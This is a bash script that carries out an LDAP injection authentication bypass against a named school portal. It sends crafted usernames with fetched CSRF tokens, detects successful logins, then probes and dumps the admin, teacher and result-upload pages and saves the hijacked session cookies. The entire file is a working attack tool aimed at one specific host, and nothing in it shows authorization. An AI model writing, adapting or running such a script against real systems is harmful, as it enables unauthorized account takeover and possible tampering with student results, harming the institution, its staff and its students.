#!/bin/bash

BASE_URL="https://portal.cloudcampus24.com"
OUTPUT_FILE="ldap_injection_success.txt"

echo "========================================" | tee "$OUTPUT_FILE"
echo "LDAP Injection Authentication Bypass" | tee -a "$OUTPUT_FILE"
echo "Target: $BASE_URL" | tee -a "$OUTPUT_FILE"
echo "Date: $(date)" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"

# Test LDAP injection payloads
ldap_payloads=(
    'admin@dcc)(&))'
    'admin@dcc)(|(password=*))'
    'Admin@dcc)(&))'
    'TEACHER001@dcc)(&))'
    'teacher@dcc)(&))'
)

for payload in "${ldap_payloads[@]}"; do
    echo -e "\n[*] Testing LDAP injection with: $payload" | tee -a "$OUTPUT_FILE"

    # Get login page and CSRF token
    LOGIN_PAGE=$(curl -s -c "ldap_test_${payload//[^a-zA-Z]/_}.txt" "${BASE_URL}/UserAuth/Login")
    LDAP_CSRF=$(echo "$LOGIN_PAGE" | grep -oP '__RequestVerificationToken" type="hidden" value="\K[^"]+' | head -1)

    echo "[*] CSRF Token: ${LDAP_CSRF:0:50}..." | tee -a "$OUTPUT_FILE"

    # Attempt login with LDAP injection
    LOGIN_RESULT=$(curl -s -L -b "ldap_test_${payload//[^a-zA-Z]/_}.txt" -c "ldap_test_${payload//[^a-zA-Z]/_}.txt" \
        -X POST "${BASE_URL}/UserAuth/Login" \
        -d "UserName=${payload}&Password=anything&__RequestVerificationToken=${LDAP_CSRF}")

    # Check if login was successful
    if echo "$LOGIN_RESULT" | grep -qi "welcome\|dashboard" && ! echo "$LOGIN_RESULT" | grep -qi "invalid\|incorrect\|login"; then
        echo "[!] *** LOGIN SUCCESSFUL! ***" | tee -a "$OUTPUT_FILE"
        echo "[!] Payload: $payload" | tee -a "$OUTPUT_FILE"

        # Extract username from response
        USERNAME=$(echo "$LOGIN_RESULT" | grep -oP 'Welcome[^<]*' | head -1)
        echo "[!] Logged in as: $USERNAME" | tee -a "$OUTPUT_FILE"

        # Try to access admin panel
        ADMIN_PANEL=$(curl -s -b "ldap_test_${payload//[^a-zA-Z]/_}.txt" "${BASE_URL}/Admin")

        if echo "$ADMIN_PANEL" | grep -qi "admin\|dashboard\|panel"; then
            echo "[!] *** ADMIN PANEL ACCESSIBLE! ***" | tee -a "$OUTPUT_FILE"
            echo "$ADMIN_PANEL" | head -100 | tee -a "$OUTPUT_FILE"
        fi

        # Try to access teacher panel
        TEACHER_PANEL=$(curl -s -b "ldap_test_${payload//[^a-zA-Z]/_}.txt" "${BASE_URL}/Teacher")

        if echo "$TEACHER_PANEL" | grep -qi "teacher\|result\|marks"; then
            echo "[!] *** TEACHER PANEL ACCESSIBLE! ***" | tee -a "$OUTPUT_FILE"
            echo "$TEACHER_PANEL" | head -100 | tee -a "$OUTPUT_FILE"
        fi

        # Try to access result modification
        RESULT_UPLOAD=$(curl -s -b "ldap_test_${payload//[^a-zA-Z]/_}.txt" "${BASE_URL}/Result/Upload")

        if [ $? -eq 0 ] && ! echo "$RESULT_UPLOAD" | grep -qi "404\|not found"; then
            echo "[!] *** RESULT UPLOAD PAGE ACCESSIBLE! ***" | tee -a "$OUTPUT_FILE"
            echo "$RESULT_UPLOAD" | head -100 | tee -a "$OUTPUT_FILE"
        fi

        # Save successful cookies
        cp "ldap_test_${payload//[^a-zA-Z]/_}.txt" "successful_ldap_cookies.txt"

        echo "[+] Successful session saved to: successful_ldap_cookies.txt" | tee -a "$OUTPUT_FILE"

    else
        echo "[-] Login failed or redirected to login page" | tee -a "$OUTPUT_FILE"

        # Check what the response contains
        if echo "$LOGIN_RESULT" | grep -qi "invalid\|incorrect"; then
            echo "    Error: Invalid credentials" | tee -a "$OUTPUT_FILE"
        elif echo "$LOGIN_RESULT" | grep -qi "login"; then
            echo "    Error: Redirected back to login" | tee -a "$OUTPUT_FILE"
        fi
    fi
done

echo -e "\n========================================" | tee -a "$OUTPUT_FILE"
echo "LDAP Injection Testing Complete" | tee -a "$OUTPUT_FILE"
echo "Results saved to: $OUTPUT_FILE" | tee -a "$OUTPUT_FILE"
echo "========================================" | tee -a "$OUTPUT_FILE"
